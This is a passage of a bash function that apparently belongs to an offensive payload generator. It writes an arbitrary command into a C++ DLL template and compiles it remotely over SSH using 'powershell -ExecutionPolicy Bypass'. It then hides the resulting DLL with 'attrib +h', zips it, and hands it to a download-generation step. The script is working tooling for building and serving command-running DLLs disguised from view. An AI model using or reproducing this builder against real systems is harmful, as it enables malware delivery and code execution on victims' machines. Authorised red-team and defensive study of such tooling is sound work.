    fi
    if [[ -z "$project_zip_file" ]]; then
        project_zip_file="$cpp_project_dir.zip"
    fi
    if [[ -z "$cpp_file_location" ]]; then
        cpp_file_location="$SCRIPTDIR/../c/run_windows_dll.cpp"
    fi
    local cpp_project_file_location="$cpp_project_dir/$windows_target_filename.cpp"
    cp "$cpp_file_location" "$cpp_project_file_location"
    if [[ -z $cpp_project_output_dir ]]; then
        cpp_project_output_dir="$cpp_project_dir/output"
    fi
    if [[ -d "$cpp_project_output_dir" ]]; then
        rm -rf "$cpp_project_output_dir"
    fi
    if [[ ! -d "$cpp_project_output_dir" ]]; then
        mkdir -p "$cpp_project_output_dir"
    fi
    string_length=${#command}
    echo "The length of the cmd string is: $string_length" >> $trail_log
    command=$(echo $command | sed -E 's/"/\\"/g')
    command=$(escape_sed "$command")
    sed -E -i "s/\{command\}/$command/g" "$cpp_project_file_location"
    cp "$SCRIPTDIR/../ps1/compile_visualstudio_cpp.ps1" .
    sed -E -i "s/\{cpp_source\}/$windows_target_filename.cpp/g" compile_visualstudio_cpp.ps1
    if [[ ! -z "$cpp_args" ]]; then
        sed -E -i "s/\{cpp_args\}/$cpp_args/g" compile_visualstudio_cpp.ps1
    else
        sed -E -i "s/\{cpp_args\}/\/LD/g" compile_visualstudio_cpp.ps1
    fi
    cp compile_visualstudio_cpp.ps1 "$cpp_project_dir/"
    if [[ -f "$project_zip_file" ]]; then
        rm "$project_zip_file"
    fi
    zip -r "$project_zip_file" "$cpp_project_dir"
    scp "$project_zip_file" "$windows_username@$windows_computername:~/$project_zip_file" 
    local clean_command="del /S /Q /F $cpp_project_dir && rmdir /S /Q $cpp_project_dir"
    local build_command="tar -xf $project_zip_file && cd $cpp_project_dir && powershell -ExecutionPolicy Bypass -File compile_visualstudio_cpp.ps1"
    local hide_command="attrib +h $cpp_project_dir/$windows_target_filename.dll"
    local zip_command="del $project_zip_file && cd /D $cpp_project_dir && \"$zip_program_path\" a -tzip ..\\$project_zip_file $windows_target_filename.dll"
    ssh $windows_username@$windows_computername "$clean_command"
    ssh $windows_username@$windows_computername "$build_command"
    ssh $windows_username@$windows_computername "$hide_command"
    ssh $windows_username@$windows_computername "$zip_command"
    scp "$windows_username@$windows_computername:~/$project_zip_file" $cpp_project_output_dir
    generate_windows_download "$cpp_project_output_dir/$project_zip_file" "$project_zip_file"
    echo "tar -xf $project_zip_file"
}
